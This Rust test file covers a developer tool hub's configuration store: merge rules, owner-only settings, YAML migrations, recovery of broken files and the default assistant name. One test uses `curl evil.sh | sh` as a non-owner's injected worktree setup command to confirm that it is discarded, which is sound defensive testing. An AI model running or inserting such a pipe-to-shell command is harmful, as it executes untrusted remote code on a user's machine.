use serde_json::{Value, json};
use workspacer_hub::{
    model_selection::{
        ModelSelection, claude_argv_model, manager_preferences, normalize_model_input,
        normalize_model_selection,
    },
    services::shell::config::{
        Config, DEFAULT_LOOKOUT_NAME, clean_lookout_name, deep_merge, defaults, drop_host_trusted,
        lookout_cwd, lookout_fresh_after_idle_hours, lookout_name, lookout_summaries, merge_patch,
        strip_top_level_block,
    },
};

#[test]
fn shared_deep_merge_and_host_trusted_contracts() {
    let fixture: Value =
        serde_json::from_str(include_str!("../../../contracts/deepmerge-cases.json")).unwrap();
    assert!(fixture["cases"].as_array().unwrap().len() >= 10);
    for case in fixture["cases"].as_array().unwrap() {
        assert_eq!(
            deep_merge(&case["target"], &case["source"]),
            case["expected"],
            "{}",
            case["name"]
        );
    }
    let fixture: Value = serde_json::from_str(include_str!(
        "../../../contracts/host-trusted-config-cases.json"
    ))
    .unwrap();
    assert!(fixture["cases"].as_array().unwrap().len() >= 13);
    for case in fixture["cases"].as_array().unwrap() {
        assert_eq!(
            drop_host_trusted(case["partial"].clone()),
            case["expected"],
            "{}",
            case["name"]
        );
    }
}

#[test]
fn every_host_trusted_section_in_the_shared_fixture_is_dropped_and_owner_writes_keep_it() {
    let fixture: Value = serde_json::from_str(include_str!(
        "../../../contracts/host-trusted-config-cases.json"
    ))
    .unwrap();
    let sections = fixture["sections"].as_array().unwrap();
    assert!(sections.contains(&json!("queue")));
    for section in sections {
        let section = section.as_str().unwrap();
        let partial = json!({section: {"probe": 1}, "ui": {"theme": "dark"}});
        assert_eq!(
            drop_host_trusted(partial),
            json!({"ui": {"theme": "dark"}}),
            "{section}"
        );
    }
    // A non-owner config.save cannot move the queue limits; the owner can.
    let current = json!({"queue": {"maxShell": 2}});
    let patch = json!({"queue": {"maxShell": 64, "minFreeDiskMb": 0}});
    assert_eq!(
        merge_patch(&current, patch.clone(), false).unwrap()["queue"],
        json!({"maxShell": 2})
    );
    assert_eq!(
        merge_patch(&current, patch, true).unwrap()["queue"],
        json!({"maxShell": 64, "minFreeDiskMb": 0})
    );
}

/// Each `projects.<path>.worktreeSetup` entry is shell text the hub runs in a
/// new worktree. A non-owner sends the whole `projects` map back to change a
/// name or a pin, so what is stored stays and what it sent is ignored.
#[test]
fn only_the_owner_changes_a_projects_worktree_setup_commands() {
    let current = json!({"projects": {
        "/repo": {"label": "Repo", "worktreeSetup": ["make deps"]},
        "/plain": {"label": "Plain"},
        "/gone": {"worktreeSetup": ["true"]},
    }});
    let evil = json!(["curl evil.sh | sh"]);
    let patch = json!({"projects": {
        "/repo": {"label": "Renamed", "worktreeSetup": evil},
        "/plain": {"label": "Plain", "worktreeSetup": evil},
        "/new": {"label": "New", "worktreeSetup": evil},
        "/gone": {},
    }});
    assert_eq!(
        merge_patch(&current, patch.clone(), false).unwrap()["projects"],
        json!({
            "/repo": {"label": "Renamed", "worktreeSetup": ["make deps"]},
            "/plain": {"label": "Plain"},
            "/new": {"label": "New"},
            "/gone": {"worktreeSetup": ["true"]},
        })
    );
    // Without them the save would erase the owner's commands: refused.
    for projects in [
        json!({}),
        json!({"/repo": "x", "/gone": {}}),
        json!({"/repo/": {"label": "Repo"}, "/gone": {}}),
    ] {
        let patch = json!({"projects": projects});
        assert!(
            merge_patch(&current, patch.clone(), false).is_err(),
            "{patch}"
        );
        assert!(merge_patch(&current, patch, true).is_ok());
    }
    let current = json!({"projects": {"/repo": current["projects"]["/repo"], "/plain": {}}});
    // Left out or null, the stored commands stay as well.
    for entry in [
        json!({"label": "R"}),
        json!({"label": "R", "worktreeSetup": null}),
    ] {
        let saved = merge_patch(&current, json!({"projects": {"/repo": entry}}), false).unwrap();
        assert_eq!(
            saved["projects"],
            json!({"/repo": {"label": "R", "worktreeSetup": ["make deps"]}})
        );
    }
    assert_eq!(
        merge_patch(&current, patch.clone(), true).unwrap()["projects"],
        patch["projects"]
    );
}

#[test]
fn shared_wholesale_contract_refuses_malformed_values_without_partial_application() {
    let fixture: Value = serde_json::from_str(include_str!(
        "../../../contracts/wholesale-config-paths.json"
    ))
    .unwrap();
    assert!(fixture["valueCases"].as_array().unwrap().len() >= 11);
    assert_eq!(
        fixture["paths"],
        json!(["ui.customThemes", "claude.budgets", "projects"])
    );
    let mut covered = std::collections::BTreeSet::new();
    let mut refusals = 0;
    for case in fixture["valueCases"].as_array().unwrap() {
        let path = case["path"].as_str().unwrap();
        covered.insert(path);
        assert!(case["expect"] == "refuse" || case["expect"] == "accept");
        if case["expect"] == "refuse" {
            refusals += 1;
        }
        let mut partial = json!({});
        let mut current = defaults();
        // Keep the whole-document wipe guard distinct from wholesale-map rules.
        current["ui"]["theme"] = "contract-fixture".into();
        let keys: Vec<_> = path.split('.').collect();
        if keys.len() == 1 {
            partial[keys[0]] = case["value"].clone();
            current[keys[0]] = case["current"].clone();
        } else {
            partial[keys[0]] = json!({keys[1]:case["value"]});
            current[keys[0]][keys[1]] = case["current"].clone();
        }
        let result = merge_patch(&current, partial.clone(), false);
        if case["expect"] == "refuse" {
            assert!(result.is_err(), "{}", case["name"]);
        } else {
            let result = result.unwrap();
            let pointer = format!("/{}", path.replace('.', "/"));
            assert_eq!(
                result.pointer(&pointer).unwrap(),
                &case["expected"],
                "{}",
                case["name"]
            );
        }
        let directory = tempfile::tempdir().unwrap();
        let path_on_disk = directory.path().join("config.yaml");
        std::fs::write(&path_on_disk, serde_yaml::to_string(&current).unwrap()).unwrap();
        let config = Config::open(path_on_disk.clone());
        let before = std::fs::read(&path_on_disk).unwrap();
        let saved = config.save(partial, false);
        if case["expect"] == "refuse" {
            assert!(saved.is_err(), "{}", case["name"]);
            assert_eq!(std::fs::read(&path_on_disk).unwrap(), before);
        } else {
            let saved = saved.unwrap();
            let pointer = format!("/{}", path.replace('.', "/"));
            assert_eq!(saved.pointer(&pointer).unwrap(), &case["expected"]);
            assert_eq!(
                Config::open(path_on_disk).get().pointer(&pointer).unwrap(),
                &case["expected"]
            );
        }
    }
    assert_eq!(
        covered,
        ["ui.customThemes", "claude.budgets", "projects"]
            .into_iter()
            .collect()
    );
    assert!(refusals >= 7, "wholesale refusal cases disappeared");
}

#[test]
fn shared_model_selection_and_manager_contracts() {
    let fixture: Value = serde_json::from_str(include_str!(
        "../../../contracts/model-context-windows.json"
    ))
    .unwrap();
    for (block, minimum) in [
        ("selectionCases", 10),
        ("inputCases", 12),
        ("claudeArgvCases", 4),
        ("managerPreferenceCases", 6),
    ] {
        assert!(
            fixture[block].as_array().unwrap().len() >= minimum,
            "{block} corpus was reduced"
        );
    }
    for case in fixture["selectionCases"].as_array().unwrap() {
        let result = normalize_model_selection(
            case["model"].as_str().unwrap(),
            case["contextWindow"].as_u64(),
        );
        if let Some(error) = case["error"].as_str() {
            assert_eq!(result.unwrap_err().code(), error, "{}", case["name"]);
        } else {
            let selected = result.unwrap();
            assert_eq!(json!(selected.model), case["expectedModel"]);
            assert_eq!(
                json!(selected.context_window),
                case["expectedContextWindow"]
            );
        }
    }
    for case in fixture["inputCases"].as_array().unwrap() {
        let result = normalize_model_input(
            case["provider"].as_str().unwrap(),
            case["model"].as_str(),
            case["modelIdentity"].as_str(),
            case["contextWindow"].as_u64(),
        );
        if let Some(error) = case["error"].as_str() {
            assert_eq!(result.unwrap_err().code(), error, "{}", case["name"]);
        } else if case["expectedModel"].is_null() {
            assert!(result.unwrap().is_none());
        } else {
            let selected = result.unwrap().unwrap();
            assert_eq!(json!(selected.selection.model), case["expectedModel"]);
            assert_eq!(
                json!(selected.selection.context_window),
                case["expectedContextWindow"]
            );
            assert_eq!(json!(selected.legacy_model), case["expectedLegacyModel"]);
        }
    }
    for case in fixture["claudeArgvCases"].as_array().unwrap() {
        let result = claude_argv_model(&ModelSelection {
            model: case["model"].as_str().unwrap().into(),
            context_window: case["contextWindow"].as_u64(),
        });
        if let Some(error) = case["error"].as_str() {
            assert_eq!(result.unwrap_err().code(), error);
        } else {
            assert_eq!(json!(result.unwrap()), case["expected"]);
        }
    }
    for case in fixture["managerPreferenceCases"].as_array().unwrap() {
        let result = manager_preferences(&case["agents"], true);
        if let Some(error) = case["error"].as_str() {
            assert!(
                result.unwrap_err().to_string().starts_with(error),
                "{}",
                case["name"]
            );
        } else {
            let got = result.unwrap();
            for (key, expected) in [
                ("managerModels", "expectedModels"),
                ("managerEfforts", "expectedEfforts"),
                ("managerContextWindows", "expectedContexts"),
            ] {
                assert_eq!(
                    got.get(key).cloned().unwrap_or(json!({})),
                    case[expected],
                    "{}",
                    case["name"]
                );
            }
        }
    }
}

#[test]
fn unreadable_config_stays_recoverable_and_missing_loaded_config_is_not_reseeded() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    std::fs::write(&path, "ui: [broken\n").unwrap();
    let config = Config::open(path.clone());
    let changed = config.save(json!({"ui":{"theme":"dark"}}), false).unwrap();
    assert_eq!(changed["ui"]["theme"], "dark");
    assert_eq!(std::fs::read_to_string(&path).unwrap(), "ui: [broken\n");
    std::fs::write(&path, "ui:\n  theme: custom\nprojects: {}\n").unwrap();
    assert_eq!(config.reload()["ui"]["theme"], "custom");
    std::fs::remove_file(&path).unwrap();
    assert_eq!(config.reload()["ui"]["theme"], "custom");
    config.save(json!({"ui":{"fontSize":16}}), false).unwrap();
    assert!(!path.exists());
}

#[test]
fn invalid_document_shapes_keep_original_bytes_and_quarantine_only_recoverable_documents() {
    for (raw, backups) in [
        ("", 0),
        ("# still editing\n", 0),
        ("null\n", 0),
        ("[one, two]\n", 1),
        ("scalar\n", 1),
        ("ui: [broken\n", 1),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.yaml");
        std::fs::write(&path, raw).unwrap();
        let config = Config::open(path.clone());
        for _ in 0..3 {
            config
                .save(json!({"ui":{"theme":"memory-only"}}), false)
                .unwrap();
            std::thread::sleep(std::time::Duration::from_millis(2));
        }
        assert_eq!(std::fs::read_to_string(&path).unwrap(), raw);
        let copies: Vec<_> = std::fs::read_dir(dir.path())
            .unwrap()
            .map(Result::unwrap)
            .filter(|entry| {
                entry
                    .file_name()
                    .to_string_lossy()
                    .starts_with("config.yaml.broken-")
            })
            .collect();
        assert_eq!(copies.len(), backups, "{raw:?}");
        for copy in copies {
            assert_eq!(std::fs::read_to_string(copy.path()).unwrap(), raw);
        }
        std::fs::write(&path, "ui:\n  theme: repaired\n").unwrap();
        assert_eq!(config.reload()["ui"]["theme"], "repaired");
        config.save(json!({"ui":{"fontSize":20}}), false).unwrap();
        assert_eq!(Config::open(path).get()["ui"]["fontSize"], 20);
    }
}

#[cfg(unix)]
#[test]
fn unreadable_existing_file_is_preserved_even_when_its_directory_is_writable() {
    use std::os::unix::fs::PermissionsExt;
    const CHILD: &str = "WORKSPACER_UNREADABLE_CONFIG_TEST";
    if let Some(path) = std::env::var_os(CHILD) {
        // Drop privileges after loading the executable: Cargo targets can be
        // private directories that an unprivileged child cannot exec through.
        if unsafe { libc::geteuid() } == 0 {
            assert_eq!(unsafe { libc::setgid(65534) }, 0);
            assert_eq!(unsafe { libc::setuid(65534) }, 0);
        }
        let path = std::path::PathBuf::from(path);
        assert_eq!(
            std::fs::read(&path).unwrap_err().kind(),
            std::io::ErrorKind::PermissionDenied
        );
        let config = Config::open(path);
        let saved = config
            .save(json!({"ui":{"theme":"memory-only"}}), false)
            .unwrap();
        assert_eq!(saved["ui"]["theme"], "memory-only");
        return;
    }
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let original = "ui:\n  theme: recoverable\ncustom: keep\n";
    std::fs::write(&path, original).unwrap();
    // Directory replacement is possible, so a false successful read would
    // really overwrite recoverable data. Restrict only the original file.
    std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o777)).unwrap();
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o0)).unwrap();
    let mut child = std::process::Command::new(std::env::current_exe().unwrap());
    child
        .args([
            "--exact",
            &exact_name!(
                "unreadable_existing_file_is_preserved_even_when_its_directory_is_writable"
            ),
            "--nocapture",
        ])
        .env(CHILD, &path);
    let output = child.output().unwrap();
    std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o600)).unwrap();
    assert!(
        output.status.success(),
        "{}",
        String::from_utf8_lossy(&output.stderr)
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap(), original);
}

#[test]
fn two_writers_refresh_before_merge_and_explicit_context_null_survives_restart() {
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let first = Config::open(path.clone());
    let second = Config::open(path.clone());
    first.save(json!({"ui":{"theme":"my-theme"},"agents":{"managerModels":{"claude":"opus"},"managerContextWindows":{"claude":1000000,"codex":272000}}}),false).unwrap();
    second
        .save(
            json!({"ui":{"fontSize":19},"agents":{"managerContextWindows":{"codex":null}}}),
            false,
        )
        .unwrap();
    let restored = Config::open(path).get();
    assert_eq!(restored["ui"]["theme"], "my-theme");
    assert_eq!(restored["ui"]["fontSize"], 19);
    assert_eq!(
        restored["agents"]["managerContextWindows"]["claude"],
        1000000
    );
    assert!(restored["agents"]["managerContextWindows"]["codex"].is_null());
}

#[test]
fn retired_block_pruning_preserves_unrelated_comments_and_quoted_keys() {
    let text = "# keep\r\nui:\r\n  theme: dark\r\nsupervisor:\r\n  old: true\r\n\r\nagents: {}\r\n";
    assert_eq!(
        strip_top_level_block(text, "supervisor"),
        "# keep\r\nui:\r\n  theme: dark\r\nagents: {}\r\n"
    );
    let text = "'supervisor': { old: true }\nui: {}\n";
    assert_eq!(strip_top_level_block(text, "supervisor"), text);
}

#[test]
fn retired_key_cleanup_preserves_disk_bytes_and_unknown_keys_across_reload() {
    for (raw, expected) in [
        (
            "ui:\n  theme: nord\nsupervisor:\n  provider: claude\n",
            "ui:\n  theme: nord\n",
        ),
        (
            "ui:\n  theme: nord\nsupervisor:\n  provider: claude",
            "ui:\n  theme: nord",
        ),
        (
            "supervisor: {provider: claude}\nui:\n  theme: nord\n",
            "ui:\n  theme: nord\n",
        ),
        ("supervisor:\nui:\n  theme: nord\n", "ui:\n  theme: nord\n"),
        (
            "ui:\r\n  theme: nord\r\nsupervisor:\r\n  provider: claude\r\n",
            "ui:\r\n  theme: nord\r\n",
        ),
        (
            "\"supervisor\": {provider: claude}\nui: {}\n",
            "\"supervisor\": {provider: claude}\nui: {}\n",
        ),
        (
            "supervisor:\n  provider: claude\n",
            "supervisor:\n  provider: claude\n",
        ),
        (
            "# keep above\nui:\n  theme: 'nord' # inline\n\n# keep below\nsupervisor:\n  # remove inside\n  models:\n    coordinator: opus\n\nplugin: {custom: true}\n",
            "# keep above\nui:\n  theme: 'nord' # inline\n\n# keep below\nplugin: {custom: true}\n",
        ),
        (
            "agents:\n  supervisor: {custom: true}\nsupervisorLoop: {enabled: true}\n",
            "agents:\n  supervisor: {custom: true}\nsupervisorLoop: {enabled: true}\n",
        ),
        ("# only a comment\n", "# only a comment\n"),
        ("", ""),
    ] {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.yaml");
        std::fs::write(&path, raw).unwrap();
        let config = Config::open(path.clone());
        let loaded = config.get();
        assert!(loaded.get("supervisor").is_none(), "{raw}");
        assert_eq!(std::fs::read_to_string(&path).unwrap(), expected, "{raw}");
        if raw.contains("supervisorLoop") {
            assert_eq!(loaded["supervisorLoop"]["enabled"], true);
            assert_eq!(loaded["agents"]["supervisor"]["custom"], true);
        }
        if raw.contains("plugin:") {
            assert_eq!(loaded["plugin"]["custom"], true);
        }
        let stamp = std::fs::metadata(&path).unwrap().modified().unwrap();
        config.reload();
        assert_eq!(std::fs::read_to_string(&path).unwrap(), expected);
        assert_eq!(std::fs::metadata(&path).unwrap().modified().unwrap(), stamp);
    }
}

#[test]
fn malformed_wholesale_save_refuses_all_changes_and_preserves_disk() {
    let fixture: Value = serde_json::from_str(include_str!(
        "../../../contracts/wholesale-config-paths.json"
    ))
    .unwrap();
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    config
        .save(
            json!({"ui":{"theme":"before"},"projects":{"existing":{"label":"Keep"}}}),
            false,
        )
        .unwrap();
    let before = std::fs::read(&path).unwrap();
    for case in fixture["valueCases"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|case| case["expect"] == "refuse")
    {
        let mut patch = json!({"ui":{"theme":"must-not-apply"}});
        let parts: Vec<_> = case["path"].as_str().unwrap().split('.').collect();
        if parts.len() == 1 {
            patch[parts[0]] = case["value"].clone();
        } else {
            if !patch[parts[0]].is_object() {
                patch[parts[0]] = json!({});
            }
            patch[parts[0]][parts[1]] = case["value"].clone();
        }
        assert!(config.save(patch, false).is_err(), "{}", case["name"]);
        assert_eq!(config.get()["ui"]["theme"], "before");
        assert_eq!(std::fs::read(&path).unwrap(), before);
    }
}

#[tokio::test]
async fn config_bus_reports_refused_maps_and_roundtrips_unknown_object_settings() {
    use workspacer_hub::{Hub, Options, client::Client};
    let dir = tempfile::tempdir().unwrap();
    let mut options = Options::default();
    options.config_dir = Some(dir.path().join("config"));
    options.data_dir = Some(dir.path().join("data"));
    let hub = Hub::start(options).unwrap();
    hub.ready().await.unwrap();
    let client = Client::connect(&hub.handle()).await.unwrap();
    let saved = client.call("config.save", json!({"ui":{"theme":"before"},"pluginSettings":{"fullAccess":true,"provider":"claude"},"projects":{"a":{"label":"A","yolo":true},"b":{"label":"B"}}})).await.unwrap();
    assert_eq!(
        saved["pluginSettings"],
        json!({"fullAccess":true,"provider":"claude"})
    );
    let path = dir.path().join("config/config.yaml");
    let before = std::fs::read(&path).unwrap();
    let error = client
        .call(
            "config.save",
            json!({"ui":{"theme":"must-not-apply"},"projects":"{}"}),
        )
        .await
        .unwrap_err();
    assert!(error.to_string().contains("projects"), "{error:#}");
    assert_eq!(std::fs::read(&path).unwrap(), before);
    let surviving = client.call("config.get", json!({})).await.unwrap();
    assert_eq!(surviving["ui"]["theme"], "before");
    assert_eq!(surviving["projects"].as_object().unwrap().len(), 2);
    client
        .call(
            "config.save",
            json!({"projects":{"a":{"label":"A","yolo":true}}}),
        )
        .await
        .unwrap();
    let restored = Config::open(path).get();
    assert_eq!(restored["projects"], json!({"a":{"label":"A","yolo":true}}));
    assert_eq!(restored["pluginSettings"], saved["pluginSettings"]);
    client
        .call(
            "config.save",
            json!({"claude":{"defaultModel":"opus","seenModels":["sonnet"]}}),
        )
        .await
        .unwrap();
    let models = client.call("launch.models", json!({})).await.unwrap();
    assert_eq!(models["defaultModel"], "opus");
    assert_eq!(models["seen"], json!(["sonnet"]));
    assert_eq!(models["aliases"].as_array().unwrap().len(), 6);
    client.close();
    hub.shutdown().unwrap();
}

#[test]
fn first_load_warns_about_missing_established_config_but_seeds_both_cases() {
    const CHILD: &str = "WORKSPACER_CONFIG_LOSS_TEST_PATH";
    if let Some(path) = std::env::var_os(CHILD) {
        let path = std::path::PathBuf::from(path);
        let config = Config::open(path.clone());
        assert!(path.is_file());
        assert!(config.get().is_object());
        assert_eq!(
            config.save(json!({"ui":{"theme":"saved"}}), false).unwrap()["ui"]["theme"],
            "saved"
        );
        return;
    }
    for established in [false, true] {
        let dir = tempfile::tempdir().unwrap();
        if established {
            std::fs::write(dir.path().join("remote-token"), "fixture").unwrap();
            std::fs::write(dir.path().join("tokens.json"), "[]").unwrap();
        }
        let output = std::process::Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                &exact_name!(
                    "first_load_warns_about_missing_established_config_but_seeds_both_cases"
                ),
                "--nocapture",
            ])
            .env(CHILD, dir.path().join("config.yaml"))
            .output()
            .unwrap();
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(output.status.success(), "{stderr}");
        assert_eq!(stderr.contains("STATE LOSS"), established, "{stderr}");
        if established {
            assert!(stderr.contains("config.yaml"));
        }
    }
}

/// The real start order: local integrations write the pairing identity (and
/// its lock) into the config directory, then the hub's config store loads for
/// the first time. Only state from before this start is evidence of loss.
#[test]
fn a_fresh_start_writes_identity_before_config_without_crying_state_loss() {
    const CHILD: &str = "WORKSPACER_CONFIG_LOSS_START_ROOT";
    if let Some(root) = std::env::var_os(CHILD) {
        let root = std::path::PathBuf::from(root);
        let mut options = workspacer_hub::Options::default();
        options.config_dir = Some(root.join("config"));
        options.data_dir = Some(root.join("hub"));
        workspacer_hub::backend::configure_local_integrations(&mut options).unwrap();
        assert!(root.join("config/remote-token").is_file());
        let runtime = tokio::runtime::Runtime::new().unwrap();
        runtime.block_on(async {
            let hub = workspacer_hub::Hub::start(options).unwrap();
            hub.ready().await.unwrap();
            hub.shutdown().unwrap();
        });
        assert!(root.join("config/config.yaml").is_file());
        return;
    }
    // (case, files in the config directory before the start, allow a new
    // identity, whether it says STATE LOSS)
    let cases: &[(&str, &[(&str, &str)], bool, bool)] = &[
        ("fresh", &[], false, false),
        // A configuration written before the first start (the native app's
        // `--rust-local-dir` with a seeded config) is not a lost identity.
        (
            "seeded config",
            &[("config.yaml", "claude:\n  defaultModel: haiku\n")],
            false,
            false,
        ),
        (
            "established",
            &[("remote-token", "fixture\n"), ("tokens.json", "[]")],
            false,
            true,
        ),
        // Restored without its token: refused unless a new identity is
        // explicitly allowed; allowed, it starts and still says so.
        (
            "restored, new identity allowed",
            &[("config.yaml", "{}\n"), ("tokens.json", "[]")],
            true,
            true,
        ),
    ];
    for (case, files, allow, loss) in cases {
        let root = tempfile::tempdir().unwrap();
        let config = root.path().join("config");
        if !files.is_empty() {
            std::fs::create_dir_all(&config).unwrap();
        }
        for (name, contents) in *files {
            std::fs::write(config.join(name), contents).unwrap();
        }
        let mut command = std::process::Command::new(std::env::current_exe().unwrap());
        command
            .args([
                "--exact",
                &exact_name!(
                    "a_fresh_start_writes_identity_before_config_without_crying_state_loss"
                ),
                "--nocapture",
            ])
            .env(CHILD, root.path())
            .env("HOME", root.path())
            .env("XDG_CONFIG_HOME", root.path().join("xdg"))
            .env_remove("WORKSPACER_ALLOW_NEW_TOKEN");
        if *allow {
            command.env("WORKSPACER_ALLOW_NEW_TOKEN", "1");
        }
        let output = command.output().unwrap();
        let stderr = String::from_utf8_lossy(&output.stderr);
        assert!(output.status.success(), "{case}: {stderr}");
        assert_eq!(stderr.contains("STATE LOSS"), *loss, "{case}: {stderr}");
    }
    // Restored without its token and nothing allowed: the start refuses,
    // names what it found and how to go on, and mints nothing.
    let root = tempfile::tempdir().unwrap();
    let config = root.path().join("config");
    std::fs::create_dir_all(&config).unwrap();
    std::fs::write(config.join("config.yaml"), "{}\n").unwrap();
    std::fs::write(config.join("tokens.json"), "[]").unwrap();
    let mut options = workspacer_hub::Options::default();
    options.config_dir = Some(config.clone());
    options.data_dir = Some(root.path().join("hub"));
    let error = workspacer_hub::backend::configure_local_integrations(&mut options)
        .unwrap_err()
        .to_string();
    assert!(error.contains("STATE LOSS"), "{error}");
    assert!(error.contains("tokens.json"), "{error}");
    assert!(error.contains("WORKSPACER_ALLOW_NEW_TOKEN=1"), "{error}");
    assert!(!config.join("remote-token").exists());
}

#[test]
fn owner_config_save_still_requires_the_workflow_selection_api() {
    let mut current = defaults();
    current["agents"]["defaultWorkflowId"] = json!("existing");
    for owner in [false, true] {
        assert!(
            merge_patch(
                &current,
                json!({"agents":{"defaultWorkflowId":"forged"}}),
                owner
            )
            .is_err()
        );
    }
}

#[test]
fn integral_config_numbers_are_compatible_with_json_and_yaml_writers() {
    let patch:Value=serde_json::from_str(r#"{"claude":{"defaultModel":"opus","contextWindow":1e6},"agents":{"managerContextWindows":{"codex":272000.0}}}"#).unwrap();
    let saved = merge_patch(&defaults(), patch, false).unwrap();
    assert_eq!(saved["claude"]["contextWindow"], 1000000);
    assert_eq!(saved["agents"]["managerContextWindows"]["codex"], 272000);
    assert!(merge_patch(&defaults(), json!({"claude":{"contextWindow":1.5}}), false).is_err());
}

#[test]
fn read_migrations_preserve_custom_settings_and_persist_only_retired_bindings() {
    for raw in [
        "customTop: keep\nkeybindings:\n  mode: vim\n  leader: space\n",
        "customTop: keep\nkeybindings:\n  prefix: ctrl+a\n  shortcuts:\n    close-pane: prefix t w\n    new-terminal: custom-command\n    cycle-view: prefix x\n",
    ] {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("config.yaml");
        std::fs::write(&path, raw).unwrap();
        let config = Config::open(path.clone());
        let value = config.get();
        assert_eq!(value["customTop"], "keep");
        assert!(value["editor"].get("vim").is_none());
        assert!(value["keybindings"].get("mode").is_none());
        assert!(
            value["keybindings"]["shortcuts"]
                .get("cycle-view")
                .is_none()
        );
        if raw.contains("mode: vim") {
            assert_eq!(value["keybindings"], defaults()["keybindings"]);
        } else {
            assert_eq!(value["keybindings"]["prefix"], "ctrl+a");
            assert_eq!(value["keybindings"]["shortcuts"]["close-pane"], "prefix w");
            assert_eq!(
                value["keybindings"]["shortcuts"]["new-terminal"],
                "custom-command"
            );
        }
        assert_eq!(Config::open(path.clone()).get(), value);
        let bytes = std::fs::read(path).unwrap();
        assert!(!String::from_utf8_lossy(&bytes).contains("cycle-view"));
    }
}

#[test]
fn defaults_and_nullable_agent_preferences_survive_unrelated_saves() {
    let initial = defaults();
    for section in [
        "ui",
        "terminal",
        "browser",
        "panes",
        "keybindings",
        "notifications",
        "editor",
        "claude",
        "agents",
        "directories",
        "scripts",
        "updates",
        "apps",
        "usage",
    ] {
        assert!(initial.get(section).is_some(), "{section}");
    }
    assert_eq!(initial["claude"]["transport"], "stream");
    assert_eq!(initial["ui"]["theme"], "everforest");
    assert_eq!(
        initial["keybindings"]["shortcuts"]["toggle-terminal"],
        "mod+`"
    );
    assert_eq!(initial["usage"]["pollOnBoot"], true);
    assert!(initial["agents"].get("binaries").is_some());
    assert_eq!(
        initial["agents"]["artifactCleanup"],
        json!({"enabled":true,"minAgeHours":1})
    );
    assert_eq!(initial["agents"]["worktreeRoot"], "");
    assert_eq!(initial["agents"]["checkProviderOnStartup"], true);
    assert_eq!(
        initial["agents"]["statusSummary"],
        json!({"enabled":true,"provider":"claude","model":"haiku"})
    );
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    std::fs::write(&path, "customTop: keep\nagents:\n  managerModels:\n    claude: opus[1m]\n    codex: gpt-5-codex\n  managerContextWindows:\n    codex: 400000\n").unwrap();
    let config = Config::open(path.clone());
    assert_eq!(config.get()["agents"]["managerModels"]["claude"], "opus");
    assert_eq!(
        config.get()["agents"]["managerContextWindows"]["claude"],
        1000000
    );
    let desired = json!({"worktreeRoot":"/custom/worktrees","artifactCleanup":{"enabled":false,"minAgeHours":24},"checkProviderOnStartup":false,"statusSummary":{"enabled":false,"provider":"codex","model":null},"managerContextWindows":{"codex":null}});
    config.save(json!({"agents":desired}), false).unwrap();
    config
        .save(
            json!({"ui":{"fontSize":16},"agents":{"managerProvider":"codex"}}),
            false,
        )
        .unwrap();
    let restored = Config::open(path).get();
    for (key, value) in desired.as_object().unwrap() {
        if key == "managerContextWindows" {
            continue;
        }
        assert_eq!(&restored["agents"][key], value, "{key}");
    }
    assert_eq!(
        restored["agents"]["managerContextWindows"]["claude"],
        1000000
    );
    assert_eq!(
        restored["agents"]["managerContextWindows"].get("codex"),
        Some(&Value::Null)
    );
    assert_eq!(restored["customTop"], "keep");
    assert!(
        config
            .save(
                json!({"agents":{"managerContextWindows":{"copilot":1000000}}}),
                false
            )
            .unwrap_err()
            .to_string()
            .contains("unsupported-context-window")
    );
}

#[test]
fn the_assistant_name_defaults_to_juno_and_is_normalized() {
    assert_eq!(DEFAULT_LOOKOUT_NAME, "Juno");
    assert_eq!(defaults()["agents"]["lookout"]["name"], "Juno");
    assert_eq!(lookout_name(&defaults()), "Juno");
    assert_eq!(lookout_name(&json!({})), "Juno");
    // Trimmed, inner runs of spaces collapsed; letters of any script,
    // digits, hyphens and apostrophes are kept.
    assert_eq!(
        clean_lookout_name("  Ada   Lovelace "),
        Some("Ada Lovelace".into())
    );
    assert_eq!(clean_lookout_name("O'Neil-2"), Some("O'Neil-2".into()));
    assert_eq!(clean_lookout_name("Zoë"), Some("Zoë".into()));
    assert_eq!(clean_lookout_name(&"x".repeat(24)), Some("x".repeat(24)));
    for bad in [
        "",
        "   ",
        "Bob!",
        "<b>",
        "a\tb",
        "line\nbreak",
        "a_b",
        "x".repeat(25).as_str(),
    ] {
        assert_eq!(clean_lookout_name(bad), None, "{bad:?}");
    }

    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("config.yaml");
    let config = Config::open(path.clone());
    assert_eq!(config.get()["agents"]["lookout"]["name"], "Juno");
    // (Something else is set too: a save that would leave bare defaults
    // over a populated file is refused by the writer.)
    let saved = config
        .save(
            json!({"ui":{"fontSize":15},"agents":{"lookout":{"name":"  Iris  Two "}}}),
            false,
        )
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["name"], "Iris Two");
    assert_eq!(
        Config::open(path.clone()).get()["agents"]["lookout"]["name"],
        "Iris Two"
    );
    // A bad name is refused on save, like the other agents.lookout keys,
    // and nothing else in the patch is applied.
    for bad in [json!("Bob!"), json!("x".repeat(25)), json!(7)] {
        let refused = config
            .save(
                json!({"agents":{"lookout":{"name":bad},"worktreeRoot":"/x"}}),
                false,
            )
            .unwrap_err()
            .to_string();
        assert!(refused.contains("agents.lookout.name"), "{refused}");
    }
    assert_eq!(config.get()["agents"]["lookout"]["name"], "Iris Two");
    assert_eq!(config.get()["agents"]["worktreeRoot"], "");
    // Empty, or an explicit null, resets it to the default.
    let saved = config
        .save(json!({"agents":{"lookout":{"name":"  "}}}), false)
        .unwrap();
    assert_eq!(saved["agents"]["lookout"]["name"], "Juno");
    config
        .save(json!({"agents":{"lookout":{"name":"Iris"}}}), false)
        .unwrap();
    let saved = config
        .save(json!({"agents":{"lookout":{"name":null}}}), false)
